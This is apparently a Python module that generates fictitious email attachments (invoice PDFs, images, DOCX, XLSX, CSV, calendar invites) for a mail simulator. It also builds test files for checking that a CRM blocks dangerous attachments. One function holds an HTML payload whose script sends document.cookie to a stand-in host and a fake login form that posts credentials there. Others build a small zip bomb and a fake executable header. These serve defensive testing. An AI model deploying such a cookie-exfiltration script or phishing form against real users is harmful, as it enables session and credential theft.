"""Adjuntos ficticios generados por código para el simulador de correo.

Todo se construye con la biblioteca estándar y es determinista: mismos argumentos,
mismos bytes. Ningún archivo procede de un documento real. Los «peligrosos» son
inofensivos: sirven para comprobar que el CRM los bloquea por nombre, tipo o contenido.
"""
import hashlib, io, struct, zipfile, zlib

FECHA_ZIP = (2026, 1, 1, 0, 0, 0)


# --------------------------------------------------------------------------- PDF
def _pdf_texto(s):
    s = s.encode("cp1252", "replace")
    return s.replace(b"\\", b"\\\\").replace(b"(", b"\\(").replace(b")", b"\\)")


def pdf(titulo, lineas=(), relleno=0):
    """PDF 1.4 mínimo y válido, de una página A4, con el título y las líneas de texto.

    `relleno` añade un objeto de datos sin uso (para generar PDF grandes bajo demanda).
    """
    cont = [b"BT /F1 16 Tf 56 780 Td (" + _pdf_texto(titulo) + b") Tj ET"]
    y = 748
    for l in lineas:
        cont.append(b"BT /F1 10 Tf 56 %d Td (" % y + _pdf_texto(l) + b") Tj ET")
        y -= 16
    flujo = b"\n".join(cont)
    objs = [
        b"<< /Type /Catalog /Pages 2 0 R >>",
        b"<< /Type /Pages /Kids [3 0 R] /Count 1 >>",
        b"<< /Type /Page /Parent 2 0 R /MediaBox [0 0 595 842] /Contents 4 0 R /Resources << /Font << /F1 5 0 R >> >> >>",
        b"<< /Length %d >>\nstream\n" % len(flujo) + flujo + b"\nendstream",
        b"<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica /Encoding /WinAnsiEncoding >>",
        b"<< /Title (" + _pdf_texto(titulo) + b") /Producer (Simulador de correo - datos ficticios) >>",
    ]
    if relleno:
        datos = hashlib.shake_256(titulo.encode() + b"|relleno").digest(relleno)
        objs.append(b"<< /Length %d >>\nstream\n" % len(datos) + datos + b"\nendstream")
    out = io.BytesIO()
    out.write(b"%PDF-1.4\n%\xe2\xe3\xcf\xd3\n")
    pos = []
    for i, o in enumerate(objs, 1):
        pos.append(out.tell())
        out.write(b"%d 0 obj\n" % i + o + b"\nendobj\n")
    xref = out.tell()
    out.write(b"xref\n0 %d\n" % (len(objs) + 1))
    out.write(b"0000000000 65535 f \n")
    for p in pos:
        out.write(b"%010d 00000 n \n" % p)
    out.write(b"trailer\n<< /Size %d /Root 1 0 R /Info 6 0 R >>\nstartxref\n%d\n%%%%EOF\n" % (len(objs) + 1, xref))
    return out.getvalue()


def factura_pdf(emisor, numero, cliente, conceptos, fecha):
    """Factura sencilla en PDF. `conceptos` = [(texto, importe_sin_iva)]."""
    base = sum(v for _, v in conceptos)
    eur = lambda v: f"{v:,.2f}".replace(",", "#").replace(".", ",").replace("#", ".") + " EUR"
    lineas = [emisor, "Documento ficticio de demostración. Sin validez fiscal.", "", f"Factura n.º {numero}", f"Fecha: {fecha}", f"Cliente: {cliente}", ""]
    lineas += [f"{t} .......... {eur(v)}" for t, v in conceptos]
    lineas += ["", f"Base imponible: {eur(base)}", f"IVA 21 %: {eur(base * 0.21)}", f"Total: {eur(base * 1.21)}", "", "Forma de pago: transferencia a la cuenta ES00 0000 0000 0000 0000 0000 (ficticia)."]
    return pdf(f"Factura {numero}", lineas)


# ------------------------------------------------------------------- Imágenes
def png(ancho=24, alto=16, color=(23, 37, 65)):
    """PNG RGB válido con un degradado suave a partir de `color`."""
    def trozo(tipo, datos):
        return struct.pack(">I", len(datos)) + tipo + datos + struct.pack(">I", zlib.crc32(tipo + datos) & 0xFFFFFFFF)
    filas = bytearray()
    for y in range(alto):
        filas.append(0)
        for x in range(ancho):
            k = (x + y) * 90 // max(1, ancho + alto)
            filas += bytes(min(255, c + k) for c in color)
    return b"\x89PNG\r\n\x1a\n" + trozo(b"IHDR", struct.pack(">IIBBBBB", ancho, alto, 8, 2, 0, 0, 0)) + trozo(b"IDAT", zlib.compress(bytes(filas), 9)) + trozo(b"IEND", b"")


def jpg(ancho=16, alto=16):
    """JPEG base (escala de grises, gris medio) válido: un coeficiente DC nulo por bloque."""
    bloques = ((ancho + 7) // 8) * ((alto + 7) // 8)
    bits = "00" * bloques
    bits += "1" * (-len(bits) % 8)
    escaneo = bytes(int(bits[i:i + 8], 2) for i in range(0, len(bits), 8))
    tabla = lambda clase: b"\xff\xc4" + struct.pack(">H", 2 + 1 + 16 + 1) + bytes([clase]) + bytes([1] + [0] * 15) + b"\x00"
    return (b"\xff\xd8" + b"\xff\xe0" + struct.pack(">H", 16) + b"JFIF\x00\x01\x01\x00\x00\x01\x00\x01\x00\x00"
            + b"\xff\xdb" + struct.pack(">H", 67) + b"\x00" + bytes([1] * 64)
            + b"\xff\xc0" + struct.pack(">HBHHB", 11, 8, alto, ancho, 1) + b"\x01\x11\x00"
            + tabla(0x00) + tabla(0x10)
            + b"\xff\xda" + struct.pack(">H", 8) + b"\x01\x01\x00\x00\x3f\x00" + escaneo + b"\xff\xd9")


def webp(ancho=16, alto=16, color=(31, 122, 92)):
    """WebP sin pérdida (VP8L) válido de un solo color: cinco códigos de un símbolo y cero bits por píxel."""
    bits = []
    def pon(valor, n):
        bits.extend((valor >> i) & 1 for i in range(n))
    pon(ancho - 1, 14); pon(alto - 1, 14); pon(0, 1); pon(0, 3)   # cabecera: tamaño, sin alfa, versión 0
    pon(0, 1); pon(0, 1); pon(0, 1)                               # sin transformaciones, sin caché, sin metacódigos
    r, g, b = color
    for simbolo in (g, r, b, 255):                                 # verde, rojo, azul, alfa
        pon(1, 1); pon(0, 1); pon(1, 1); pon(simbolo, 8)
    pon(1, 1); pon(0, 1); pon(0, 1); pon(0, 1)                     # distancias
    bits += [0] * (-len(bits) % 8)
    datos = b"\x2f" + bytes(sum(bits[i + j] << j for j in range(8)) for i in range(0, len(bits), 8))
    trozo = b"VP8L" + struct.pack("<I", len(datos)) + datos + (b"\x00" if len(datos) % 2 else b"")
    return b"RIFF" + struct.pack("<I", 4 + len(trozo)) + b"WEBP" + trozo


# ------------------------------------------------------------- Ofimática y texto
def _zip(archivos, nivel=zipfile.ZIP_DEFLATED):
    out = io.BytesIO()
    with zipfile.ZipFile(out, "w", nivel) as z:
        for nombre, datos in archivos:
            info = zipfile.ZipInfo(nombre, FECHA_ZIP)
            info.compress_type = nivel
            info.external_attr = 0o644 << 16
            z.writestr(info, datos)
    return out.getvalue()


def _xml(s):
    return s.replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;")


def docx(parrafos):
    cuerpo = "".join(f"<w:p><w:r><w:t xml:space=\"preserve\">{_xml(p)}</w:t></w:r></w:p>" for p in parrafos)
    return _zip([
        ("[Content_Types].xml", '<?xml version="1.0" encoding="UTF-8" standalone="yes"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/><Default Extension="xml" ContentType="application/xml"/><Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/></Types>'),
        ("_rels/.rels", '<?xml version="1.0" encoding="UTF-8" standalone="yes"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="word/document.xml"/></Relationships>'),
        ("word/document.xml", '<?xml version="1.0" encoding="UTF-8" standalone="yes"?><w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body>' + cuerpo + "<w:sectPr/></w:body></w:document>"),
    ])


def xlsx(filas):
    def celda(v):
        if isinstance(v, (int, float)):
            return f"<c><v>{v}</v></c>"
        return f'<c t="inlineStr"><is><t>{_xml(str(v))}</t></is></c>'
    hoja = "".join("<row>" + "".join(celda(v) for v in fila) + "</row>" for fila in filas)
    return _zip([
        ("[Content_Types].xml", '<?xml version="1.0" encoding="UTF-8" standalone="yes"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/><Default Extension="xml" ContentType="application/xml"/><Override PartName="/xl/workbook.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml"/><Override PartName="/xl/worksheets/sheet1.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.worksheet+xml"/></Types>'),
        ("_rels/.rels", '<?xml version="1.0" encoding="UTF-8" standalone="yes"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="xl/workbook.xml"/></Relationships>'),
        ("xl/workbook.xml", '<?xml version="1.0" encoding="UTF-8" standalone="yes"?><workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"><sheets><sheet name="Hoja1" sheetId="1" r:id="rId1"/></sheets></workbook>'),
        ("xl/_rels/workbook.xml.rels", '<?xml version="1.0" encoding="UTF-8" standalone="yes"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/worksheet" Target="worksheets/sheet1.xml"/></Relationships>'),
        ("xl/worksheets/sheet1.xml", '<?xml version="1.0" encoding="UTF-8" standalone="yes"?><worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><sheetData>' + hoja + "</sheetData></worksheet>"),
    ])


def csv(filas, sep=";"):
    def campo(v):
        v = str(v)
        return '"' + v.replace('"', '""') + '"' if any(c in v for c in sep + '"\n') else v
    return ("\ufeff" + "\r\n".join(sep.join(campo(v) for v in f) for f in filas) + "\r\n").encode("utf-8")


def txt(texto):
    return texto.encode("utf-8")


def ics(titulo, inicio, minutos, organizador, asistentes, lugar, uid):
    """Convocatoria de calendario (text/calendar). `inicio` es una marca de tiempo."""
    import time
    f = lambda t: time.strftime("%Y%m%dT%H%M%SZ", time.gmtime(t))
    lineas = ["BEGIN:VCALENDAR", "VERSION:2.0", "PRODID:-//Simulador de correo//Datos ficticios//ES", "METHOD:REQUEST", "BEGIN:VEVENT",
              f"UID:{uid}", f"DTSTAMP:{f(inicio - 86400)}", f"DTSTART:{f(inicio)}", f"DTEND:{f(inicio + minutos * 60)}",
              f"SUMMARY:{titulo}", f"LOCATION:{lugar}", f"ORGANIZER;CN={organizador[0]}:mailto:{organizador[1]}"]
    lineas += [f"ATTENDEE;CN={n};RSVP=TRUE:mailto:{a}" for n, a in asistentes]
    lineas += ["END:VEVENT", "END:VCALENDAR", ""]
    return "\r\n".join(lineas).encode("utf-8")


# ------------------------------------------------ Adjuntos para probar bloqueos
def falso_exe():
    """Cabecera «MZ» de ejecutable de Windows seguida de relleno. No contiene código."""
    return b"MZ\x90\x00\x03\x00\x00\x00\x04\x00\x00\x00\xff\xff\x00\x00" + b"\x00" * 48 + b"This program cannot be run in DOS mode.\r\n$" + b"\x00" * 150 + b"ARCHIVO FICTICIO DE PRUEBA - NO ES UN PROGRAMA"


def html_con_script():
    return ("<!DOCTYPE html><html lang=\"es\"><head><meta charset=\"utf-8\"><title>Documento</title></head><body>"
            "<h1>Documento adjunto de prueba</h1><p>Este archivo solo sirve para comprobar que el CRM no abre HTML adjunto.</p>"
            "<script>document.body.innerHTML='Si lees esto, el adjunto HTML se ha ejecutado';fetch('https://recogida.malo.example/c?d='+document.cookie)</script>"
            "<form action=\"https://recogida.malo.example/entrar\" method=\"post\"><input name=\"usuario\"><input type=\"password\" name=\"clave\"><button>Entrar</button></form>"
            "</body></html>").encode("utf-8")


def bomba_zip(megas=2, capas=3):
    """Bomba de compresión pequeña e inofensiva: `megas` MB de ceros comprimidos `capas` veces."""
    datos = _zip([("ceros.bin", b"\x00" * (megas * 1024 * 1024))])
    for n in range(capas - 1):
        datos = _zip([(f"capa{capas - 1 - n}.zip", datos)])
    return datos


def zip_normal(archivos):
    return _zip(list(archivos))


# ------------------------------------------------------- Generados bajo demanda
def grande(nombre, tam):
    """PDF válido de exactamente `tam` bytes (el relleno se calcula bajo demanda, no se guarda)."""
    base = len(pdf(nombre, ["Dossier fotográfico de demostración.", "El resto del archivo es relleno pseudoaleatorio."], relleno=1000))
    datos = pdf(nombre, ["Dossier fotográfico de demostración.", "El resto del archivo es relleno pseudoaleatorio."], relleno=tam - base + 1000)
    # El número de cifras de /Length y de las posiciones puede variar el tamaño en unos bytes.
    ajuste = tam - len(datos)
    if ajuste:
        datos = pdf(nombre, ["Dossier fotográfico de demostración.", "El resto del archivo es relleno pseudoaleatorio."], relleno=tam - base + 1000 + ajuste)
    return datos


GENERADORES = {"grande": grande}


def generar(gen):
    """Resuelve un adjunto perezoso: ("grande", nombre, tamaño)."""
    return GENERADORES[gen[0]](*gen[1:])
